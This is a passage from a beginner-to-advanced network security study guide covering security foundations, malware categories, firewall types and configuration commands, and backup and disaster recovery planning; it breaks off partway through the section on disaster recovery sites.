# 🔒 Complete Network Security Guide — Zero to Master

> **The ultimate Network Security sheet — none to advanced.**
> Covers viruses & malware protection, firewalls, data backup/restore, LAN/WAN security, ethical hacking, encryption, authentication, modern threats (ransomware, phishing, APTs), zero trust, and the complete cybersecurity toolkit.

---

## 📑 Table of Contents

**PART 1 — FOUNDATIONS (1–10)**
1. What is Network Security?
2. Why Network Security Matters
3. CIA Triad — The Foundation
4. Threats, Vulnerabilities, Risks, Attacks
5. Attacker Types (Black/White/Grey Hat, Script Kiddies, APTs)
6. Defense in Depth
7. Security Policies & Frameworks
8. ISO 27001, NIST, CIS Controls
9. Common Compliance Standards (GDPR, HIPAA, PCI-DSS, DPDP)
10. The Attack Surface & Threat Modeling

**PART 2 — VIRUSES & MALICIOUS ATTACKS (11–24)**
11. What is Malware? Categories
12. Viruses — How They Work
13. Worms
14. Trojans
15. Ransomware (The Modern Plague)
16. Spyware & Adware
17. Rootkits
18. Bots & Botnets
19. Cryptojackers
20. Logic Bombs & Backdoors
21. Fileless Malware
22. How Malware Spreads (Infection Vectors)
23. Antivirus & EDR — How They Work
24. Best Anti-Malware Practices

**PART 3 — FIREWALLS (25–34)**
25. What is a Firewall? Why Use One?
26. Packet Filtering Firewalls
27. Stateful Inspection Firewalls
28. Application-Layer (Proxy) Firewalls
29. Next-Generation Firewalls (NGFW)
30. Web Application Firewalls (WAF)
31. Hardware vs Software Firewalls
32. Cloud Firewalls & Security Groups
33. Firewall Rules & Policies
34. Configuring Firewalls (Windows, Linux iptables, pfSense)

**PART 4 — DATA BACKUP & RECOVERY (35–44)**
35. Why Backup? The 3-2-1 Rule
36. Backup Types (Full, Incremental, Differential, Mirror)
37. Backup Storage Media
38. Local vs Cloud Backups
39. RAID & Redundancy
40. Disaster Recovery (DR) Planning
41. Business Continuity Planning (BCP)
42. RPO vs RTO
43. Backup Tools & Software
44. Restore Procedures & Testing

**PART 5 — LAN & WAN SECURITY (45–58)**
45. LAN Security Threats
46. ARP Spoofing & MAC Flooding
47. VLAN Security
48. Switch Security (Port Security, DHCP Snooping)
49. Wi-Fi Security (WEP/WPA/WPA2/WPA3)
50. Wi-Fi Attacks (Evil Twin, KRACK, Deauth)
51. WAN Security Overview
52. VPNs — How They Work
53. VPN Protocols (OpenVPN, WireGuard, IPSec, SSL/TLS)
54. Site-to-Site vs Remote-Access VPN
55. SD-WAN & Zero Trust Networking
56. NAC (Network Access Control)
57. Network Segmentation & DMZ
58. Wireless Network Hardening

**PART 6 — ENCRYPTION & AUTHENTICATION (59–68)**
59. Symmetric vs Asymmetric Encryption
60. Hashing (MD5, SHA-256, bcrypt, Argon2)
61. Digital Signatures
62. PKI & Certificates
63. TLS/SSL Deep Dive
64. Passwords — Storage, Cracking, Policies
65. Multi-Factor Authentication (MFA)
66. SSO, OAuth, SAML, OpenID Connect
67. Biometric Authentication
68. Hardware Security (HSM, TPM, YubiKey)

**PART 7 — COMMON ATTACKS & DEFENSES (69–80)**
69. Phishing & Social Engineering
70. Man-in-the-Middle (MITM)
71. DDoS Attacks
72. SQL Injection
73. Cross-Site Scripting (XSS)
74. CSRF
75. Brute Force & Dictionary Attacks
76. Session Hijacking
77. DNS Attacks (Spoofing, Poisoning, Hijacking)
78. Zero-Day Exploits
79. Supply Chain Attacks
80. Insider Threats

**PART 8 — ETHICAL HACKING (81–90)**
81. What is Ethical Hacking?
82. Hacking Phases (Reconnaissance → Reporting)
83. Reconnaissance (OSINT)
84. Scanning & Enumeration
85. Exploitation
86. Post-Exploitation & Privilege Escalation
87. Penetration Testing Methodology
88. Bug Bounties & Responsible Disclosure
89. Certifications (CEH, OSCP, CISSP, Security+)
90. Legal & Ethical Boundaries

**PART 9 — TOOLS & PRACTICAL (91–96)**
91. Network Scanning Tools (Nmap, Masscan)
92. Vulnerability Scanners (Nessus, OpenVAS)
93. Packet Analysis (Wireshark, tcpdump)
94. Exploitation Frameworks (Metasploit)
95. Web Testing (Burp Suite, OWASP ZAP)
96. SIEM, IDS, IPS (Splunk, Snort, Suricata)

**PART 10 — MODERN TOPICS & INTERVIEW PREP (97–100)**
97. Cloud Security & DevSecOps
98. Zero Trust Architecture
99. Common Interview Questions
100. Final Roadmap & Resources

---

## ⚡ The Big Picture

```
┌─────────────────────────────────────────────────────────────┐
│              NETWORK SECURITY                                 │
├─────────────────────────────────────────────────────────────┤
│  • Protect data confidentiality                              │
│  • Protect data integrity                                    │
│  • Ensure availability                                       │
│  • Verify identity (authentication)                          │
│  • Control access (authorization)                            │
└─────────────────────────────────────────────────────────────┘
              ▲                              ▲
              │                              │
        DEFENSIVE                        OFFENSIVE
        (Blue Team)                      (Red Team)
              │                              │
   ┌──────────────────────┐     ┌─────────────────────────┐
   │ • Firewalls           │     │ • Penetration testing   │
   │ • Antivirus / EDR     │     │ • Ethical hacking       │
   │ • Encryption          │     │ • Vulnerability research│
   │ • MFA, Auth           │     │ • Bug bounties          │
   │ • Monitoring (SIEM)   │     │ • Red team exercises    │
   │ • Backups             │     │ • Social engineering    │
   │ • Patches             │     │                         │
   └──────────────────────┘     └─────────────────────────┘
```

---

## 🎯 The 4 Pillars of Security

| Pillar | Goal |
|--------|------|
| **Prevent** | Stop attacks before they happen (firewalls, hardening) |
| **Detect** | Identify ongoing attacks (IDS, SIEM, logs) |
| **Respond** | Stop and contain (incident response) |
| **Recover** | Restore operations (backups, DR) |

---

# 1️⃣ FOUNDATIONS

---

## 1. What is Network Security?

**Network Security** = practices, policies, and technologies that protect the integrity, confidentiality, and accessibility of computer networks and data.

**Scope includes:**
- Hardware (routers, switches, firewalls)
- Software (OS, applications)
- Data (at rest, in transit, in use)
- Users (authentication, training)
- Processes (policies, incident response)

**Goal:** make sure the right people get the right data, and nobody else does.

---

## 2. Why Network Security Matters

### Cost of cybercrime (2026 estimates)
- Global annual damage: **$10+ trillion**
- Average data breach cost: **$4.5 million**
- 60% of small businesses close within 6 months of a major breach

### Famous attacks
| Year | Attack | Impact |
|------|--------|--------|
| 2017 | **WannaCry ransomware** | 200K+ computers in 150 countries; £92M for NHS |
| 2017 | **Equifax breach** | 147M people's data stolen |
| 2020 | **SolarWinds supply chain** | US gov + Fortune 500 compromised |
| 2021 | **Colonial Pipeline ransomware** | US fuel shortage; $4.4M paid |
| 2022 | **Lapsus$ attacks** | Microsoft, Nvidia, Samsung, Okta breached |
| 2023 | **MOVEit Transfer** | 2,000+ orgs affected |

### Reasons security matters
- **Financial loss** — direct theft, ransom, fines
- **Reputation damage** — lost customers
- **Legal/regulatory** — GDPR, HIPAA fines
- **Operational disruption** — downtime
- **IP theft** — trade secrets
- **National security** — critical infrastructure

---

## 3. CIA Triad — The Foundation

**Three core security principles:**

```
              CONFIDENTIALITY
              (only authorized see)
                       ●
                      ╱ ╲
                     ╱   ╲
                    ╱     ╲
                   ╱  CIA  ╲
                  ╱  TRIAD  ╲
                 ●───────────●
            INTEGRITY     AVAILABILITY
            (not modified) (when needed)
```

### Confidentiality
**Only authorized parties can read it.**
Techniques: encryption, access control, classification.

### Integrity
**Data wasn't tampered with.**
Techniques: hashing, digital signatures, version control, checksums.

### Availability
**Accessible when needed.**
Techniques: redundancy, backups, DDoS protection, load balancing.

### Extended (CIA + AAA)
- **Authentication** — proving identity
- **Authorization** — what you can do
- **Non-repudiation** — can't deny action (signatures, logs)
- **Accountability** — audit trails

---

## 4. Threats, Vulnerabilities, Risks, Attacks

Often confused — distinct concepts:

### Threat
**A potential danger.** "Someone could exploit our weak password."

### Vulnerability
**A weakness in the system.** "Our admin password is 'admin123'."

### Risk
**The likelihood × impact** of a threat exploiting a vulnerability.
```
Risk = Threat × Vulnerability × Impact
```

### Attack
**Active exploitation** of a vulnerability.

### Asset
**What you're protecting** (data, systems, reputation).

### Exploit
**Code/technique that takes advantage** of a vulnerability.

### Example
- **Asset:** customer database
- **Vulnerability:** unpatched SQL injection bug
- **Threat:** hackers trying to steal data
- **Attack:** SQL injection executed
- **Risk:** high (many records, valuable data)

---

## 5. Attacker Types

### White Hat (Ethical Hackers)
**Hack with permission** to find vulnerabilities. Good guys.

### Black Hat
**Malicious attackers** — financial gain, vandalism, espionage.

### Grey Hat
**Hack without permission** but report findings (sometimes for fee). Legally ambiguous.

### Script Kiddies
**Beginners** using tools they don't fully understand. Annoying but limited.

### Hacktivists
**Politically/ideologically motivated.** Anonymous, LulzSec, various ransomware groups.

### Cybercriminals
**Profit-driven.** Ransomware gangs, banking trojans, fraud rings.

### Nation-State Actors / APTs
**Advanced Persistent Threats** — government-sponsored, well-funded, patient. Russia, China, North Korea, USA, Israel all have offensive capabilities.

### Insiders
**Employees or contractors.** Either malicious (revenge, money) or accidental (clicked phishing).

### Cyberterrorists
**Disruption + fear.** Critical infrastructure targets.

---

## 6. Defense in Depth

**Layer your defenses** — no single layer is perfect.

```
   ┌──────────────────────────────────────────────────────────┐
   │  External: Firewall, IDS/IPS, DDoS protection             │
   │  ┌────────────────────────────────────────────────────┐   │
   │  │  Perimeter: WAF, VPN, Email filtering              │   │
   │  │  ┌──────────────────────────────────────────────┐  │   │
   │  │  │  Network: Segmentation, NAC, VLANs            │  │   │
   │  │  │  ┌──────────────────────────────────────────┐ │  │   │
   │  │  │  │  Host: Antivirus, EDR, Patching            │ │  │   │
   │  │  │  │  ┌───────────────────────────────────────┐ │ │  │   │
   │  │  │  │  │  Application: Input validation, Auth  │ │ │  │   │
   │  │  │  │  │  ┌──────────────────────────────────┐ │ │ │  │   │
   │  │  │  │  │  │  Data: Encryption, Access Control │ │ │ │  │   │
   │  │  │  │  │  └──────────────────────────────────┘ │ │ │  │   │
   │  │  │  │  └──────────────────────────────────────┘ │ │  │   │
   │  │  │  └────────────────────────────────────────────┘ │  │   │
   │  │  └───────────────────────────────────────────────────┘  │   │
   │  └────────────────────────────────────────────────────────┘   │
   └──────────────────────────────────────────────────────────────┘
```

Like an onion — attacker must peel through each layer.

---

## 7. Security Policies & Frameworks

**Security policy** = formal rules governing how to protect assets.

### Common policy areas
- **Acceptable Use Policy (AUP)** — what users can/can't do
- **Password Policy** — complexity, rotation
- **BYOD** (Bring Your Own Device)
- **Incident Response Plan**
- **Disaster Recovery Plan**
- **Data Classification** (public, internal, confidential, secret)
- **Access Control Policy**
- **Patch Management**
- **Remote Work Policy**
- **Vendor / Third-Party Policy**

### Why policies matter
- Set expectations
- Legal compliance
- Auditable
- Consistent enforcement

---

## 8. ISO 27001, NIST, CIS Controls

**Frameworks** = structured approaches to security.

### ISO 27001
International standard for **Information Security Management Systems (ISMS)**. Certifiable.

### NIST Cybersecurity Framework
5 functions:
- **Identify**
- **Protect**
- **Detect**
- **Respond**
- **Recover**

### CIS Controls (Top 18)
Practical, prioritized list:
1. Inventory of hardware
2. Inventory of software
3. Data protection
4. Secure configuration
5. Account management
6. Access control
7. Continuous vulnerability management
... and 11 more

### Other frameworks
- **COBIT** — IT governance
- **ITIL** — IT service management
- **SOC 2** — service organization controls
- **PCI-DSS** — payment cards
- **OWASP Top 10** — web vulnerabilities
- **MITRE ATT&CK** — adversary tactics & techniques (very popular)

---

## 9. Common Compliance Standards

| Standard | Region | Covers |
|----------|--------|--------|
| **GDPR** | EU | Personal data of EU residents |
| **CCPA** | California | Consumer privacy |
| **HIPAA** | US | Health data |
| **PCI-DSS** | Global | Payment cards |
| **SOX** | US | Financial reporting (public cos) |
| **FERPA** | US | Education records |
| **DPDP Act** | India | Digital Personal Data Protection (2023) |
| **LGPD** | Brazil | Like GDPR |
| **PIPEDA** | Canada | Personal info |
| **NDB** | Australia | Notifiable data breaches |
| **POPIA** | South Africa | Personal info |

**Fines can be enormous:**
- GDPR — up to **4% of global revenue** or €20M
- HIPAA — up to $1.9M per violation
- PCI-DSS — $5K-$100K per month for non-compliance

---

## 10. The Attack Surface & Threat Modeling

### Attack Surface
**All points where an attacker could enter.**
- External (public APIs, websites)
- Internal (employees, devices)
- Physical (servers, USB ports)
- Social (people)

**Reducing the attack surface = closing unused doors.**

### Threat Modeling
**Systematic approach to identify threats.**

**STRIDE model:**
- **S**poofing
- **T**ampering
- **R**epudiation
- **I**nformation disclosure
- **D**enial of service
- **E**levation of privilege

**Process:**
1. Decompose application
2. Identify threats (STRIDE)
3. Rate threats (DREAD, CVSS)
4. Mitigate

### MITRE ATT&CK
Catalog of real-world adversary **Tactics, Techniques, and Procedures (TTPs)**. Used to:
- Test defenses (red teaming)
- Detect attacks (blue teaming)
- Communicate threats

---

# 2️⃣ VIRUSES & MALICIOUS ATTACKS

---

## 11. What is Malware? Categories

**Malware** = "**mal**icious soft**ware**" — any software designed to harm, exploit, or otherwise compromise systems.

### Categories
- **Virus** — attaches to files, spreads when run
- **Worm** — self-replicates over network
- **Trojan** — disguised as legitimate
- **Ransomware** — encrypts files, demands payment
- **Spyware** — secretly monitors
- **Adware** — unwanted ads
- **Rootkit** — hides at OS/kernel level
- **Botnet** — turns device into "bot"
- **Cryptojacker** — uses your CPU for crypto mining
- **Logic bomb** — triggers at specific event
- **Backdoor** — unauthorized access entry
- **Fileless malware** — runs in memory, no disk file

---

## 12. Viruses — How They Work

**Like biological viruses** — attach to host, replicate, spread.

### Lifecycle
1. **Dormant** — sits idle until triggered
2. **Propagation** — replicates to other files/systems
3. **Triggering** — activates (date, event)
4. **Execution** — performs malicious payload

### Types
- **File infector** — attaches to .exe files
- **Macro virus** — Word/Excel macros (still common!)
- **Boot sector virus** — infects boot record
- **Polymorphic** — changes code to evade detection
- **Metamorphic** — completely rewrites itself

### Famous viruses
- **Brain (1986)** — first PC virus
- **ILOVEYOU (2000)** — $10B in damages
- **Mydoom (2004)** — fastest spreader ever
- **Stuxnet (2010)** — targeted Iran's nuclear program

### How to recognize
- Slow performance
- Crashes / freezes
- Unknown processes
- Disk space disappearing
- Strange pop-ups
- Files modified/missing

---

## 13. Worms

**Self-replicating** — spreads over network without user action.

### Key differences from viruses
- Don't need a host file
- Spread automatically
- Often exploit network vulnerabilities

### Famous worms
- **Morris Worm (1988)** — first major internet worm
- **Code Red (2001)** — exploited IIS
- **SQL Slammer (2003)** — infected 75K servers in 10 minutes!
- **Conficker (2008)** — infected millions
- **WannaCry (2017)** — ransomware worm hybrid; exploited EternalBlue

### How they spread
- Open shares (SMB)
- Email
- USB drives
- Network exploits
- Vulnerable services

---

## 14. Trojans

**Disguised as legitimate software** but contain malicious payload. From the Trojan Horse myth.

### Types
- **Backdoor Trojan** — opens remote access
- **Banking Trojan** — steals credentials (Zeus, Emotet)
- **Downloader** — downloads more malware
- **Dropper** — installs other malware
- **Remote Access Trojan (RAT)** — full control of victim
- **Rootkit Trojan** — hides itself
- **DDoS Trojan** — adds device to botnet
- **Fake AV** — pretends to find viruses, asks for payment

### How they get in
- Pirated software
- Email attachments
- Fake updates
- Malicious downloads
- Bundled with legitimate software

---

## 15. Ransomware (The Modern Plague)

**Encrypts your files** and demands payment to decrypt.

### How ransomware works
```
1. Initial access (phishing, exploit, RDP brute force)
2. Establish foothold
3. Lateral movement (spread within network)
4. Data exfiltration (steal first, encrypt later)
5. Encryption (AES + RSA usually)
6. Ransom note appears
7. Demand crypto payment (Bitcoin, Monero)
```

### Famous ransomware
- **CryptoLocker (2013)** — $3M stolen
- **WannaCry (2017)** — exploited SMB worm
- **NotPetya (2017)** — actually wiper disguised; $10B damage
- **Ryuk** — targeted big companies
- **REvil / Sodinokibi** — REvil gang
- **Conti** — leaked playbook online
- **LockBit** — largest ransomware-as-a-service
- **ALPHV/BlackCat** — modern RaaS
- **Akira** — modern (2023+)

### Double extortion
Modern ransomware:
1. Steals data
2. Encrypts files
3. Threatens to leak if not paid

Even with backups, you face data leak.

### Prevention
- Backup (offline, immutable!)
- Patch (especially RDP, SMB)
- MFA on remote access
- Email filtering
- Endpoint protection (EDR)
- Network segmentation
- Limit admin rights
- User training

### Should you pay?
**Generally NO.**
- Funds criminals
- May not get key
- May get re-attacked
- Legal issues (sanctions in some countries)

But sometimes business survival requires it.

---

## 16. Spyware & Adware

### Spyware
**Secretly collects info** — keystrokes, screenshots, browsing history.

Examples:
- **Pegasus** (NSO Group) — used by governments to spy on journalists
- **FinFisher / FinSpy**
- **DarkHotel** — targeted business travelers
- **Stalkerware** — sold to abusive partners

### Adware
**Forces unwanted ads** — pop-ups, browser hijacking.

Less harmful than spyware but annoying and can slow systems.

### Keyloggers
Special spyware that records every keystroke. Hardware + software variants.

---

## 17. Rootkits

**Hide deep in OS** (kernel level), nearly invisible.

### Types
- **Kernel-level** — runs at highest privilege
- **Bootkit** — infects boot loader (UEFI/BIOS)
- **Hypervisor** — sits below OS
- **User-mode** — easier to detect
- **Firmware** — hides in hardware firmware

### Why dangerous
- Survives reinstallation
- Hides from antivirus
- Hard to detect/remove
- Full system control

### Detection
- Specialized rootkit scanners (chkrootkit, rkhunter)
- Memory analysis
- Behavioral analysis
- Compare with known-good baseline

---

## 18. Bots & Botnets

**Botnet** = network of infected devices (bots) controlled by attacker.

### Uses
- **DDoS attacks** — flood targets
- **Spam** — millions of emails
- **Credential stuffing**
- **Cryptojacking**
- **Click fraud**
- **Proxying** for other attacks

### Famous botnets
- **Mirai (2016)** — infected IoT devices, took down Dyn (much of US internet)
- **Conficker** — millions of PCs
- **Zeus** — banking botnet
- **Emotet** — modular malware-as-a-service
- **Mēris** — modern, used in massive DDoS

### Command & Control (C2)
Attackers control bots via:
- Centralized server
- P2P (decentralized)
- Domain Generation Algorithm (DGA) — bots try random domains

---

## 19. Cryptojackers

**Steal CPU/GPU to mine cryptocurrency** without consent.

### Two flavors
1. **Software cryptojacking** — malware on device
2. **Browser cryptojacking** — JavaScript on visited website (Coinhive style)

### Signs
- High CPU even when idle
- Slow performance
- Overheating
- High electricity bill
- Increased fans
- Reduced battery life

### Coins mined
Usually **Monero (XMR)** — anonymous, CPU-friendly.

---

## 20. Logic Bombs & Backdoors

### Logic Bomb
**Triggers on a condition** — date, event, command.

Example: a disgruntled employee inserts code that deletes data if their name is removed from payroll.

### Backdoor
**Hidden access point** — bypasses normal auth.

**Sources:**
- Malware-installed
- Developer-installed (debugging — should be removed!)
- Supply chain
- Vendor / government mandated (controversial)

---

## 21. Fileless Malware

**Runs in memory** — leaves no disk file. Hard to detect.

### Techniques
- PowerShell scripts
- Living-off-the-land (uses legitimate tools: PowerShell, WMI, certutil)
- Macro-based
- Memory injection

### Why dangerous
- No file to scan
- Bypasses traditional AV
- Hides in legitimate processes

### Detection
- Behavior-based EDR
- Memory analysis
- Anomaly detection (process running unusual commands)

---

## 22. How Malware Spreads (Infection Vectors)

| Vector | Description |
|--------|-------------|
| **Email** | Phishing, malicious attachments (most common!) |
| **Drive-by download** | Visit a website, malware downloads silently |
| **Malvertising** | Malicious ads on legitimate sites |
| **USB drives** | Plug in infected drive |
| **Pirated software** | Cracked games/apps with bundled malware |
| **Software vulnerabilities** | Unpatched bugs |
| **Network vulnerabilities** | Open ports, weak services |
| **Supply chain** | Trusted vendor compromised (SolarWinds) |
| **Social engineering** | Tricked users |
| **Insider** | Malicious employee |
| **Watering hole** | Compromised site users frequently visit |
| **Removable media** | USB, CDs (still happens) |
| **Mobile apps** | Fake/trojanized apps |
| **Insecure Wi-Fi** | Public hotspot attacks |

---

## 23. Antivirus & EDR — How They Work

### Traditional Antivirus
**Signature-based detection.**

```
Known malware fingerprint → matches → quarantine
```

**Strengths:** catches known threats.
**Weaknesses:** zero-days, polymorphic, fileless.

### Heuristic Detection
Looks at **behavior patterns**, not exact signatures.

### Behavioral / Anomaly Detection
Detects **unusual activity** (suddenly encrypting many files → ransomware).

### EDR (Endpoint Detection and Response)
**Modern evolution.** Combines:
- Antivirus
- Behavioral analysis
- Threat hunting
- Incident response
- Real-time monitoring
- Cloud intelligence

### XDR (Extended Detection and Response)
Combines EDR + network + email + cloud + identity logs for holistic detection.

### Popular AV / EDR products
| Tool | Type |
|------|------|
| **Windows Defender** | Free, built-in, surprisingly good |
| **CrowdStrike Falcon** | Enterprise EDR (cloud-native) |
| **SentinelOne** | EDR/XDR |
| **Microsoft Defender for Endpoint** | Enterprise EDR |
| **Symantec / Norton** | Consumer + enterprise |
| **McAfee** | Consumer + enterprise |
| **Bitdefender** | Highly rated |
| **Kaspersky** | Good but politically controversial |
| **Sophos** | UTM + endpoint |
| **ESET** | Light, fast |
| **Malwarebytes** | Anti-malware specialist |
| **ClamAV** | Open source |

---

## 24. Best Anti-Malware Practices

✅ **Update OS and software** promptly
✅ **Use a reputable antivirus / EDR**
✅ **Don't click suspicious links** in emails
✅ **Don't open attachments** from unknown senders
✅ **Don't run unknown software**
✅ **Use a firewall**
✅ **Backup regularly** (offline copies!)
✅ **Use strong, unique passwords**
✅ **Enable MFA**
✅ **Limit admin privileges** — use standard accounts daily
✅ **Avoid pirated software**
✅ **Beware of USB drives** from strangers
✅ **Use HTTPS** (especially on public Wi-Fi)
✅ **Disable macros** in Office documents
✅ **Train users** — the human firewall
✅ **Network segmentation**
✅ **Email filtering** at gateway
✅ **DNS filtering** (Quad9, NextDNS)
✅ **Regular security audits**

---

# 3️⃣ FIREWALLS

---

## 25. What is a Firewall? Why Use One?

**Firewall** = network security device that monitors traffic and blocks/allows based on rules.

```
   Internet (untrusted)
         │
    ┌────▼─────┐
    │ FIREWALL │   ← inspects every packet
    └────┬─────┘
         │
    Internal Network (trusted)
```

### Why
- Block unauthorized access
- Control what apps/users can communicate
- Prevent malware spread
- Enforce policy
- Log activity

### Where firewalls live
- **Network firewall** — between networks
- **Host firewall** — on individual computer
- **Cloud firewall** — virtual, software-defined
- **Application firewall** — protects specific apps

---

## 26. Packet Filtering Firewalls

**Simplest firewall.** Inspects each packet independently.

**Checks:**
- Source/destination IP
- Source/destination port
- Protocol (TCP/UDP/ICMP)

**Stateless** — doesn't remember previous packets.

### Rule example
```
ALLOW  TCP  192.168.1.0/24  →  ANY  port 80    (web)
ALLOW  TCP  192.168.1.0/24  →  ANY  port 443   (HTTPS)
DENY   ANY  ANY              →  ANY  port 23   (telnet)
DENY   ANY  ANY              →  ANY  ANY        (default deny)
```

### Pros
- Fast (minimal processing)
- Simple

### Cons
- Doesn't understand application context
- Can't track connections (stateless)
- Vulnerable to spoofing

---

## 27. Stateful Inspection Firewalls

**Tracks connection state.** Remembers active connections.

```
You initiate connection → firewall records it
Reply comes back → firewall recognizes it as part of established connection → allows
Unrelated incoming packet → blocked
```

**Smarter than packet filter** — knows what's "expected."

**Most home routers + enterprise firewalls** use stateful inspection.

---

## 28. Application-Layer (Proxy) Firewalls

**Acts as middleman** at OSI Layer 7.

```
Client → Proxy → Server
   (proxy speaks for client)
```

**Understands application protocols** (HTTP, FTP).

**Can:**
- Inspect content
- Filter URLs
- Block specific commands
- Cache responses

**Slower than packet filtering** but smarter.

---

## 29. Next-Generation Firewalls (NGFW)

**Modern enterprise firewalls.** Combine:
- Stateful inspection
- Deep packet inspection (DPI)
- Intrusion prevention (IPS)
- Application identification
- User identity awareness
- Threat intelligence
- Sandboxing
- TLS/SSL inspection

### Popular NGFWs
- **Palo Alto Networks**
- **Fortinet FortiGate**
- **Check Point**
- **Cisco Firepower**
- **SonicWall**
- **Sophos XG**
- **pfSense (open source)**
- **OPNsense (open source)**

---

## 30. Web Application Firewalls (WAF)

**Specialized for HTTP traffic.** Protects web apps from:
- SQL injection
- XSS
- CSRF
- Brute force
- DDoS
- OWASP Top 10

### Deployment modes
- **Inline** — between users and app
- **Out-of-band** — receives mirrored traffic
- **Reverse proxy** — accepts on behalf of app
- **Cloud** — Cloudflare, AWS WAF

### Popular WAFs
- **Cloudflare**
- **AWS WAF**
- **Akamai Kona**
- **Azure Front Door / Application Gateway**
- **F5 BIG-IP ASM**
- **Imperva**
- **ModSecurity (open source)**

---

## 31. Hardware vs Software Firewalls

### Hardware
- Dedicated appliance
- High performance
- Used for whole networks
- Examples: Fortinet, Palo Alto

### Software
- Runs on existing OS
- Per-device or virtual machine
- Examples: Windows Defender Firewall, iptables, pfSense

### Both
- Defense in depth — use both!

---

## 32. Cloud Firewalls & Security Groups

### Cloud firewalls
- Virtual, software-defined
- Scalable
- Pay-as-you-go

### AWS Security Groups
- Instance-level firewall
- **Stateful**
- Allow rules only (implicit deny)

### AWS Network ACLs (NACL)
- Subnet-level
- **Stateless**
- Allow + Deny rules
- Numbered, evaluated in order

### GCP Firewall Rules
- VPC-level
- Allow + Deny
- Stateful

### Azure NSG (Network Security Groups)
- Subnet or NIC level
- Allow + Deny

### Example AWS Security Group
```
Inbound:
   Allow TCP 22 from 192.168.1.0/24   (SSH from office)
   Allow TCP 80, 443 from 0.0.0.0/0   (HTTP/S from anywhere)
Outbound:
   Allow all                           (default)
```

---

## 33. Firewall Rules & Policies

### Rule structure
```
[Action] [Protocol] [Source IP] [Source Port] [Dest IP] [Dest Port]
```

### Principles
- **Default deny** — block everything not explicitly allowed
- **Least privilege** — minimum access needed
- **Whitelist over blacklist** — list what's allowed, not what's blocked
- **Log everything** (or at least denies)
- **Review regularly** — clean up unused rules
- **Test before deploying** — wrong rule = lockout
- **Document** — why each rule exists

### Common mistakes
- Allow ALL
- Too-broad rules (`ANY → ANY`)
- Forgotten test rules in production
- Not logging
- Old rules referencing decommissioned servers

---

## 34. Configuring Firewalls

### Windows Defender Firewall
```powershell
# Show rules
Get-NetFirewallRule

# Block port
New-NetFirewallRule -DisplayName "Block 1234" -Direction Inbound -LocalPort 1234 -Protocol TCP -Action Block

# GUI: wf.msc
```

### Linux iptables
```bash
# Allow SSH from specific IP
iptables -A INPUT -p tcp -s 1.2.3.4 --dport 22 -j ACCEPT

# Allow established connections
iptables -A INPUT -m state --state RELATED,ESTABLISHED -j ACCEPT

# Drop everything else inbound
iptables -A INPUT -j DROP

# Save rules
iptables-save > /etc/iptables/rules.v4
```

### Linux ufw (simpler)
```bash
sudo ufw enable
sudo ufw allow 22/tcp
sudo ufw allow from 1.2.3.4 to any port 22
sudo ufw deny 23/tcp
sudo ufw status numbered
sudo ufw delete 3   # delete rule 3
```

### Linux nftables (modern replacement for iptables)
```bash
nft add table inet filter
nft add chain inet filter input { type filter hook input priority 0 \; }
nft add rule inet filter input tcp dport 22 accept
nft list ruleset
```

### pfSense
- Web GUI on port 443
- Visual rule editor
- Excellent free firewall OS

### Mac firewall
- System Preferences → Security → Firewall
- `sudo /usr/libexec/ApplicationFirewall/socketfilterfw`

---

# 4️⃣ DATA BACKUP & RECOVERY

---

## 35. Why Backup? The 3-2-1 Rule

**Without backups, ransomware wins. Hardware fails. Humans delete.**

### 3-2-1 Rule
```
3 copies of data
2 different storage media
1 off-site copy
```

### Modern 3-2-1-1-0
```
3 copies
2 media
1 off-site
1 immutable / air-gapped
0 errors after verification
```

### What can go wrong
- Hardware failure (disk crash, fire)
- Ransomware
- Accidental deletion
- Corruption
- Theft / loss (laptop)
- Natural disasters
- Insider sabotage

---

## 36. Backup Types

### Full Backup
**Complete copy** of all data every time.

Pros: simple, fast restore (one file).
Cons: time + storage hungry.

### Incremental Backup
**Only what changed** since LAST BACKUP (full or incremental).

Pros: fast, small.
Cons: restore needs full + every incremental in chain.

### Differential Backup
**Only what changed** since LAST FULL backup.

Pros: faster restore than incremental (just full + latest differential).
Cons: grows over time.

### Mirror / Synthetic Full
**Copy of source** kept in sync. Latest version only.

### Snapshot
**Point-in-time view** (database, VM, filesystem).

### Comparison
```
Day 1: Full backup (100 GB)
Day 2-7: Incremental — only changes (~5 GB each)
Day 8: Full again (or maintained)

Restore: Day 1 + Day 2 + Day 3 + ... (chain)

vs.

Day 1: Full (100 GB)
Day 2: Differential (5 GB — changes since Day 1)
Day 3: Differential (8 GB — all changes since Day 1)
Day 4: Differential (12 GB — all changes since Day 1)

Restore: Day 1 + latest differential (just 2 things)
```

---

## 37. Backup Storage Media

| Medium | Pros | Cons |
|--------|------|------|
| **External HDD** | Cheap, large | Can fail, easy to lose |
| **SSD** | Fast, durable | More expensive |
| **NAS** (Network Attached Storage) | Network-accessible | Cost, must be secured |
| **Tape (LTO)** | Cheap per TB, durable | Slow restore, hardware required |
| **Optical (Blu-ray, M-DISC)** | Long-lasting | Slow, capacity limited |
| **Cloud (S3, B2, Glacier)** | Off-site, scalable | Cost, internet needed, vendor lock-in |
| **USB flash** | Portable | Small, easy to lose |

---

## 38. Local vs Cloud Backups

### Local backup
- Pros: fast, no monthly cost, you control
- Cons: vulnerable to disasters at site

### Cloud backup
- Pros: off-site, durable, scalable
- Cons: ongoing cost, internet dependent, vendor risk

### Hybrid (best practice)
**Use both** — local for speed, cloud for safety.

### Popular cloud backup services
- **Backblaze** — cheap, easy
- **AWS S3 / Glacier** — enterprise
- **Azure Backup**
- **Google Cloud Storage**
- **iDrive**
- **Carbonite**
- **Acronis**
- **Veeam** (enterprise)
- **Wasabi** — no egress fees

---

## 39. RAID & Redundancy

**RAID** = Redundant Array of Independent Disks. Multiple disks acting as one.

### RAID is NOT backup!
RAID protects against disk failure. Backup protects against data loss.
- RAID doesn't help if you delete a file (deleted on all disks)
- RAID doesn't help in fire/theft
- RAID doesn't help against ransomware

### RAID Levels
| Level | Description | Failure tolerance |
|-------|-------------|-------------------|
| **0** | Striping | NONE (faster, more risk!) |
| **1** | Mirroring | 1 disk |
| **5** | Distributed parity (≥3 disks) | 1 disk |
| **6** | Double parity (≥4 disks) | 2 disks |
| **10** | Mirror of stripes (1+0) | 1 per mirror pair |

**Modern alternative:** ZFS / btrfs with built-in redundancy.

---

## 40. Disaster Recovery (DR) Planning

**Plan for catastrophic events.**

### Components
- **DR site** — alternate location
- **Replication** — keep data synced
- **Recovery procedures** — documented steps
- **Communication plan** — how to inform stakeholders
- **Testing** — regular drills

### DR Site Types
- **Hot site** — fully operational, real-time sync; expensive
- **Warm site** — partial setup, some sync
- **Cold site** — basic infrastructure, restore from backups

